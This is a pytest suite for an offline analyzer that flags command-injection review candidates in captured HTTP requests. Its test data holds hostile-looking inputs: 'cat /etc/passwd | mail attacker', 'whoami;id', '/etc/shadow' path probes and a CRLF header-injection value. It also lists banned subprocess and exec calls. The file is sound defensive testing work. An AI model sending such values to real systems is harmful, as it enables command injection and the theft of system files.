"""Command-injection surface map: command-named fields, shell-metacharacter and
path-like captured values, redaction, caps and neutrality.

Every signal is a REVIEW PRIORITY, never a verdict: these tests check that the
analyzer flags the researcher's own captured inputs (names that read like a
command sink, values that already carry shell metacharacters or look like a
path) WITHOUT inventing a payload, that it stays quiet on clean input, bounds
hostile input, and never leaks a credential.
"""
import ast
import json
import time
from urllib.parse import quote

import pytest

from raven.analyzers import cmd_injection_surface
from raven.analyzers.base import Signal, sort_signals
from raven.analyzers.cmd_injection_surface import (
    ANALYZER,
    COMMAND_NAME_KEYWORDS,
    KINDS,
    MAX_REQUESTS,
    MAX_SIGNALS,
    CapturedRequest,
    analyze_cmd_injection_surface,
)

analyze = analyze_cmd_injection_surface
BASE = "https://app.example.com"

# Fake secrets assembled from pieces so no credential-shaped literal exists here.
SECRET = "S3cr" + "etSessionValue" + "9" * 10
TOKEN = "QUERYTOKEN" + "1234567890"
FAKE_JWT = "ey" + "J" + "a" * 20 + "." + "b" * 24 + "." + "c" * 24
FAKE_KEY = "sk_" + "live_" + "a" * 24


def req(url=None, **kw):
    return CapturedRequest(url=url, **kw)


def kinds(signals):
    return [s.kind for s in signals]


def by_kind(signals, kind):
    full = kind if kind.startswith(ANALYZER) else f"{ANALYZER}.{kind}"
    found = [s for s in signals if s.kind == full]
    assert found, f"{full} not in {kinds(signals)}"
    return found[0]


def dump(signals):
    return json.dumps([s.to_dict() for s in signals], sort_keys=True)


def strings(value):
    if isinstance(value, str):
        yield value
    elif isinstance(value, dict):
        for key, item in value.items():
            yield from strings(key)
            yield from strings(item)
    elif isinstance(value, (list, tuple)):
        for item in value:
            yield from strings(item)


# ----------------------------------------------------- shell-metacharacter value

@pytest.mark.parametrize("raw, label", [
    ("a;b", "semicolon"),
    ("a|b", "pipe"),
    ("a||b", "or-list"),
    ("a&b", "ampersand"),
    ("a&&b", "and-list"),
    ("a$(b", "command-substitution"),
    ("a${b", "parameter-expansion"),
    ("a`b", "backtick"),
    ("a>b", "output-redirect"),
    ("a<b", "input-redirect"),
    ("a\nb", "newline"),
    ("a\rb", "carriage-return"),
])
def test_shell_metacharacters_in_command_field_are_medium(raw, label):
    sig = by_kind(analyze(req(f"{BASE}/run?cmd=" + quote(raw, safe=""))),
                  "shell-metacharacter-value")
    assert sig.severity == "medium" and sig.confidence == pytest.approx(0.65)
    assert label in sig.detail["metacharacters"]
    assert sig.detail["source"] == "query" and sig.detail["field"] == "cmd"


def test_metacharacter_value_in_ordinary_field_is_low():
    sig = by_kind(analyze(req(f"{BASE}/comment?note=" + quote("hi;bye", safe=""))),
                  "shell-metacharacter-value")
    assert sig.severity == "low" and sig.confidence == pytest.approx(0.5)
    assert sig.detail["name_keywords"] == []


def test_compound_sequences_are_not_double_counted_as_single_chars():
    sig = by_kind(analyze(req(f"{BASE}/run?cmd=" + quote("x && y", safe=""))),
                  "shell-metacharacter-value")
    assert "and-list" in sig.detail["metacharacters"]
    assert "ampersand" not in sig.detail["metacharacters"]


def test_metacharacters_order_is_deterministic():
    value = quote("a$(b)`c`|d;e", safe="")
    one = analyze(req(f"{BASE}/run?cmd={value}"))[0].detail["metacharacters"]
    two = analyze(req(f"{BASE}/run?cmd={value}"))[0].detail["metacharacters"]
    assert one == two and one[0] == "command-substitution"


# ------------------------------------------------------------ path-like value

@pytest.mark.parametrize("raw, kind", [
    ("/bin/ping", "unix-path"),
    ("./run.sh", "unix-path"),
    ("../../etc/hosts", "unix-path"),
    ("bin/busybox", "relative-path"),
    ("payload.exe", "executable-name"),
    ("cleanup.bat", "executable-name"),
    ("nslookup", "binary-name"),
    ("powershell", "binary-name"),
])
def test_path_like_values_in_command_field_are_low(raw, kind):
    sig = by_kind(analyze(req(f"{BASE}/run?cmd=" + quote(raw, safe=""))),
                  "path-like-value")
    assert sig.severity == "low" and sig.detail["path_kind"] == kind


def test_windows_drive_path_is_flagged():
    sig = by_kind(analyze(req(f"{BASE}/run?file=" + quote(r"C:\Windows\system32", safe=""))),
                  "path-like-value")
    assert sig.detail["path_kind"] == "windows-path"


def test_path_like_only_applies_to_command_named_fields():
    # The same path shape in a non-command field with no metacharacters is quiet.
    assert analyze(req(f"{BASE}/x?note=" + quote("/bin/ping", safe=""))) == []


def test_metacharacter_wins_over_path_shape():
    sig = analyze(req(f"{BASE}/run?cmd=" + quote("/bin/ping;id", safe="")))[0]
    assert sig.kind == "cmd_injection_surface.shell-metacharacter-value"


# ---------------------------------------------------------- command-named field

@pytest.mark.parametrize("name", sorted({
    "cmd", "command", "exec", "run", "ping", "host", "ip", "target", "domain",
    "url", "filename", "path", "action", "func", "option", "arg", "query",
    "runCommand", "exec_path", "host_name", "ip_addr", "shellCmd",
}))
def test_command_suggestive_names_produce_at_least_an_info_signal(name):
    signals = analyze(req(f"{BASE}/go?{name}=plainvalue123"))
    assert signals, name
    assert signals[0].detail["name_keywords"], name


def test_name_only_match_is_info_and_lists_keywords():
    sig = by_kind(analyze(req(f"{BASE}/go?command=status")), "command-named-field")
    assert sig.severity == "info" and sig.confidence == pytest.approx(0.4)
    assert "command" in sig.detail["name_keywords"]


def test_every_name_keyword_is_lowercase_wordlike():
    for kw in COMMAND_NAME_KEYWORDS:
        assert kw == kw.lower() and kw.isalnum()


@pytest.mark.parametrize("name", ["q", "page", "sort", "color", "qty", "title"])
def test_ordinary_names_with_plain_values_make_no_signal(name):
    assert analyze(req(f"{BASE}/list?{name}=blue")) == []


def test_short_keyword_does_not_match_inside_a_longer_word():
    # "ip" / "arg" / "run" must not match inside "zip" / "large" / "pruning".
    assert analyze(req(f"{BASE}/x?zip=10001&large=yes&pruning=on")) == []


# ---------------------------------------------- synthetic names are not keywords

def test_path_segments_do_not_self_trigger_the_path_keyword():
    # The positional field name is 'path[0]', but a clean path segment is quiet
    # (the synthetic name must not match the 'path'/'query' keyword).
    assert analyze(req(f"{BASE}/path/query/run")) == []


def test_path_segment_value_with_metacharacters_is_still_flagged_as_noncommand():
    sig = by_kind(analyze(req(f"{BASE}/exec/" + quote(";id", safe=""))),
                  "shell-metacharacter-value")
    assert sig.severity == "low" and sig.detail["source"] == "path"
    assert sig.detail["name_keywords"] == []


# -------------------------------------------------------------- input sources

def test_query_values_are_url_decoded():
    sig = by_kind(analyze(req(f"{BASE}/run?cmd=ls%20%7C%20wc")),
                  "shell-metacharacter-value")
    assert "pipe" in sig.detail["metacharacters"]


def test_matrix_path_parameters_are_read():
    sig = by_kind(analyze(req(f"{BASE}/run;cmd=" + quote("a;b", safe=""))),
                  "shell-metacharacter-value")
    assert sig.detail["source"] == "path-param" and sig.detail["field"] == "cmd"


def test_form_body_fields_are_read():
    sig = by_kind(analyze(req(f"{BASE}/run", method="POST",
                  body="cmd=" + quote("ping -c 1 && id", safe="") + "&ok=1",
                  content_type="application/x-www-form-urlencoded")),
                  "shell-metacharacter-value")
    assert sig.detail["source"] == "form" and "and-list" in sig.detail["metacharacters"]


def test_json_body_is_flattened_with_paths():
    body = {"exec": "/usr/bin/host", "cfg": {"cmd": "whoami;id"},
            "ok": "fine", "args": ["--port=22"]}
    signals = analyze(req(f"{BASE}/w", method="POST", body=body,
                          content_type="application/json"))
    fields = {s.detail["field"] for s in signals}
    assert {"exec", "cfg.cmd"} <= fields
    meta = by_kind(signals, "shell-metacharacter-value")
    assert meta.detail["source"] == "json" and meta.detail["field"] == "cfg.cmd"


def test_sniffed_json_body_without_content_type():
    body = '{"command": "cat /etc/passwd | mail attacker"}'
    sig = by_kind(analyze(req(f"{BASE}/w", method="POST", body=body)),
                  "shell-metacharacter-value")
    assert sig.detail["source"] == "json" and "pipe" in sig.detail["metacharacters"]


def test_multipart_body_is_not_parsed():
    assert analyze(req(f"{BASE}/u", method="POST",
                       body="--x\r\ncmd=a;b\r\n--x--",
                       content_type="multipart/form-data; boundary=x")) == []


# ------------------------------------------------------------------- headers

def test_scanned_header_with_metacharacters_is_flagged():
    sig = by_kind(analyze(req(BASE + "/", headers={"X-Cmd": "ls && id"})),
                  "shell-metacharacter-value")
    assert sig.detail["source"] == "header" and sig.detail["field"] == "X-Cmd"


def test_filename_header_path_shape_is_flagged():
    sig = by_kind(analyze(req(BASE + "/", headers={"X-Filename": "/etc/shadow"})),
                  "path-like-value")
    assert sig.detail["source"] == "header"


def test_unscanned_headers_are_ignored_even_with_metacharacters():
    # User-Agent / Referer legitimately carry ';' and '(' — scanning them is noise.
    assert analyze(req(BASE + "/", headers={
        "User-Agent": "Mozilla/5.0 (X11; Linux) foo|bar",
        "Referer": "https://a.io/?x=a&b", "Accept": "*/*"})) == []


def test_clean_scanned_headers_are_quiet():
    assert analyze(req(BASE + "/", headers={
        "Host": "app.example.com", "X-Forwarded-For": "203.0.113.5",
        "X-Real-IP": "203.0.113.9"})) == []


def test_raw_header_block_is_accepted():
    block = "POST /run HTTP/1.1\r\nHost: app.example.com\r\nX-Command: id;whoami\r\n\r\n"
    sig = by_kind(analyze(req(headers=block)), "shell-metacharacter-value")
    assert sig.detail["field"] == "X-Command"


# ----------------------------------------------------------- credential safety

@pytest.mark.parametrize("name", ["token", "access_token", "password", "api_key",
                                  "sessionid", "client_secret", "csrfToken"])
def test_credential_named_fields_are_never_emitted(name):
    signals = analyze(req(f"{BASE}/run?{name}=" + quote("a;b", safe="")))
    assert signals == []
    assert "a;b" not in dump(signals)


@pytest.mark.parametrize("value", [FAKE_JWT, FAKE_KEY, "Bearer " + SECRET])
def test_credential_shaped_values_are_skipped(value):
    signals = analyze(req(f"{BASE}/run?cmd=" + quote(value, safe="")))
    assert signals == []
    assert value not in dump(signals)


def test_credential_headers_are_never_read():
    signals = analyze(req(BASE + "/", headers={
        "Authorization": "Bearer " + SECRET, "Cookie": "sid=" + SECRET,
        "X-Api-Key": SECRET}))
    assert signals == []
    assert SECRET not in dump(signals)


def test_userinfo_and_token_query_params_in_a_value_are_redacted():
    value = f"https://user:{SECRET}@host.io/p?access_token={TOKEN}"
    signals = analyze(req(f"{BASE}/run?cmd=" + quote(value, safe="")))
    text = dump(signals)
    assert signals and SECRET not in text and TOKEN not in text


def test_request_url_userinfo_never_reaches_location():
    url = f"https://admin:{SECRET}@app.example.com/run?cmd=" + quote("a;b", safe="")
    signals = analyze(req(url))
    assert signals and SECRET not in dump(signals)
    assert all("admin:" not in s.location for s in signals)


def test_evidence_is_clipped_and_single_line():
    long_value = quote("x" * 500 + ";id", safe="")
    sig = analyze(req(f"{BASE}/run?cmd={long_value}"))[0]
    assert len(sig.evidence) <= 120 and "\n" not in sig.evidence


# ------------------------------------------------------- ordering / determinism

def _mixed():
    return [
        req(f"{BASE}/a?cmd=" + quote("whoami;id", safe="")),       # medium
        req(f"{BASE}/b?note=" + quote("x|y", safe="")),            # low metachar
        req(f"{BASE}/c?exec=" + quote("/bin/ping", safe="")),      # low path
        req(f"{BASE}/d?action=view"),                              # info
        req(f"{BASE}/e?host=1.2.3.4"),                             # info
    ]


def test_signals_sorted_by_review_priority_highest_first():
    signals = analyze(_mixed())
    assert signals == sort_signals(signals)
    assert [s.rank for s in signals] == sorted((s.rank for s in signals), reverse=True)
    assert signals[0].kind == "cmd_injection_surface.shell-metacharacter-value"
    assert signals[0].severity == "medium"


def test_output_is_deterministic_and_order_independent():
    forward = dump(analyze(_mixed()))
    assert forward == dump(analyze(_mixed()))
    assert forward == dump(analyze(list(reversed(_mixed()))))


def test_identical_field_across_requests_is_deduplicated():
    once = analyze([req(f"{BASE}/run?cmd=" + quote("a;b", safe=""))])
    many = analyze([req(f"{BASE}/run?cmd=" + quote("a;b", safe=""))] * 5)
    assert kinds(once) == kinds(many) == ["cmd_injection_surface.shell-metacharacter-value"]


def test_inputs_are_not_mutated():
    headers = {"X-Command": "id;whoami"}
    body = {"cmd": "ls | wc"}
    snapshot = json.dumps([headers, body], sort_keys=True)
    analyze(req(BASE + "/run", headers=headers, body=body,
                content_type="application/json"))
    assert json.dumps([headers, body], sort_keys=True) == snapshot


# ------------------------------------------------------------- input handling

def test_accepts_single_request_iterable_and_none():
    one = req(f"{BASE}/run?cmd=" + quote("a;b", safe=""))
    assert kinds(analyze(one)) == kinds(analyze([one])) == kinds(analyze(iter((one,))))
    assert analyze(None) == [] and analyze([]) == []


@pytest.mark.parametrize("bad", ["https://x", b"raw", {"cmd": "x"}, 42, [object()], [None]])
def test_wrong_types_raise_type_error(bad):
    with pytest.raises(TypeError):
        analyze(bad)


def test_request_without_url_body_or_headers_is_empty():
    assert analyze(req()) == []
    assert analyze(req(url="")) == []


@pytest.mark.parametrize("url", [
    "not a url", "ftp://[::1", "//evil.example/x",
    "/relative/run?cmd=" + quote("a;b", safe=""),
    "https://" + "a" * 20000 + "/x",
])
def test_odd_urls_never_crash(url):
    signals = analyze(req(url))
    for sig in signals:
        assert isinstance(sig, Signal) and len(sig.location) <= 300
    json.loads(dump(signals))


def test_path_only_url_still_reads_query_targets():
    sig = by_kind(analyze(req("/relative/run?cmd=" + quote("a;b", safe=""))),
                  "shell-metacharacter-value")
    assert sig.detail["field"] == "cmd"


# ------------------------------------------------------------------- caps

def test_request_cap_is_reported():
    many = [req(f"{BASE}/list?page={i}") for i in range(MAX_REQUESTS + 3)]
    signals = analyze(many)
    trunc = by_kind(signals, "input-truncated")
    assert trunc.detail["dropped_requests"] == 3


def test_signal_cap_bounds_output():
    # Distinct endpoints so each metacharacter value is a distinct shape (the
    # same field+value+target collapses to one signal by design).
    many = [req(f"{BASE}/run{i}?cmd=" + quote("x;id", safe="")) for i in range(MAX_SIGNALS + 50)]
    signals = analyze(many)
    assert len(signals) <= MAX_SIGNALS + 1  # +1 for the input-truncated signal
    assert "cmd_injection_surface.input-truncated" in kinds(signals)


def test_huge_body_and_many_fields_do_not_blow_up():
    body = "&".join(f"cmd{i}=" + quote(f"a{i};b", safe="") for i in range(50_000))
    signals = analyze(req(f"{BASE}/run", method="POST", body=body,
                          content_type="application/x-www-form-urlencoded"))
    assert isinstance(signals, list)
    assert all(isinstance(s, Signal) for s in signals)


def test_one_megabyte_of_hostile_input_is_quick():
    blob = quote(";" * 400_000, safe="")
    hostile = req("https://app.example.com/" + "p" * 500_000 + "?cmd=" + blob,
                  headers=[(f"x-{i}", "v") for i in range(5_000)],
                  body="cmd=" + ("<" * 500_000),
                  content_type="application/x-www-form-urlencoded")
    start = time.perf_counter()
    signals = analyze([hostile] + [req(f"{BASE}/q?cmd=c{i}") for i in range(100)])
    assert time.perf_counter() - start < 2.0
    assert isinstance(signals, list) and len(dump(signals)) < 400_000


# ------------------------------------------------------------- hostile content

@pytest.mark.parametrize("value", [
    "a;b\r\nX-Injected: 1", "a\x00b", "\u202eevil", "a`b`c", "x" * 5000,
    "例え;テスト", "$(` ;| &&",
])
def test_hostile_values_never_crash_and_stay_printable(value):
    signals = analyze(req(f"{BASE}/run?cmd=" + quote(value, safe="")
                          + "&note=" + quote(value, safe="")))
    for sig in signals:
        for text in strings(sig.to_dict()):
            assert text.isprintable() and len(text) <= 400, repr(text[:80])
    json.loads(dump(signals))


# ------------------------------------------------------------- neutral wording

def test_title_and_contract_are_neutral():
    sig = analyze(req(f"{BASE}/run?cmd=" + quote("a;b", safe="")))[0]
    assert sig.analyzer == ANALYZER and sig.kind in KINDS
    assert "review candidate" in sig.title.lower()
    for word in ("vulnerable", "exploitable", "payload", "confirmed"):
        assert word not in dump([sig]).lower()


def test_no_signal_output_claims_a_verdict():
    text = dump(analyze(_mixed())).lower()
    for word in ("vulnerable", "exploitable", "payload", "0wn", "confirmed vuln"):
        assert word not in text
    for sig in analyze(_mixed()):
        for key in ("observed", "inferred", "not_established", "next_steps"):
            assert key in sig.detail
        assert any("review priority only" in line for line in sig.detail["not_established"])


def test_next_steps_never_emit_a_command_to_run():
    # next_steps is prose only: it never echoes the captured value, a binary
    # name, or a command-substitution/backtick shape. (Prose punctuation such as
    # a semicolon between clauses is fine; it is not a command to run.)
    sig = analyze(req(f"{BASE}/run?cmd=" + quote("whoami;id", safe="")))[0]
    joined = " ".join(sig.detail["next_steps"]).lower()
    for marker in ("$(", "`", "whoami", "whoami;id"):
        assert marker not in joined
    assert "sending nothing new" in joined


# ------------------------------------------------------------- module contract

def test_module_docstring_states_the_golden_rule():
    assert "Signals are review priorities, never verdicts" in (cmd_injection_surface.__doc__ or "")


def test_kinds_cover_every_emitted_kind():
    produced = {s.kind for s in analyze(_mixed())}
    produced.add(f"{ANALYZER}.input-truncated")
    assert produced <= set(KINDS)
    assert all(k.startswith(ANALYZER + ".") for k in KINDS)


def test_signals_carry_references():
    sig = analyze(req(f"{BASE}/run?cmd=" + quote("a;b", safe="")))[0]
    assert sig.references and all(r.startswith("https://") for r in sig.references)


def test_module_is_offline_and_standard_library_only():
    with open(cmd_injection_surface.__file__, encoding="utf-8") as handle:
        tree = ast.parse(handle.read())
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            imported.add((node.module or "").split(".")[0])
    assert imported <= {"__future__", "json", "re", "dataclasses", "typing",
                        "urllib", "raven"}
    for banned in ("socket", "subprocess", "os", "requests", "http", "pickle"):
        assert banned not in imported


def test_source_makes_no_subprocess_exec_or_eval_call():
    # The words may appear in the docstring ("no subprocess, no exec"); what must
    # not exist is an actual call to any of them. Check the AST, not substrings.
    with open(cmd_injection_surface.__file__, encoding="utf-8") as handle:
        tree = ast.parse(handle.read())
    banned_builtins = {"exec", "eval", "compile", "__import__", "open"}
    banned_methods = {"system", "popen", "spawn", "check_output", "Popen",
                      "exec", "eval", "fork", "execv", "execve"}
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            func = node.func
            if isinstance(func, ast.Name):
                assert func.id not in banned_builtins, f"unexpected call to {func.id}"
            elif isinstance(func, ast.Attribute):
                assert func.attr not in banned_methods, f"unexpected call to .{func.attr}"
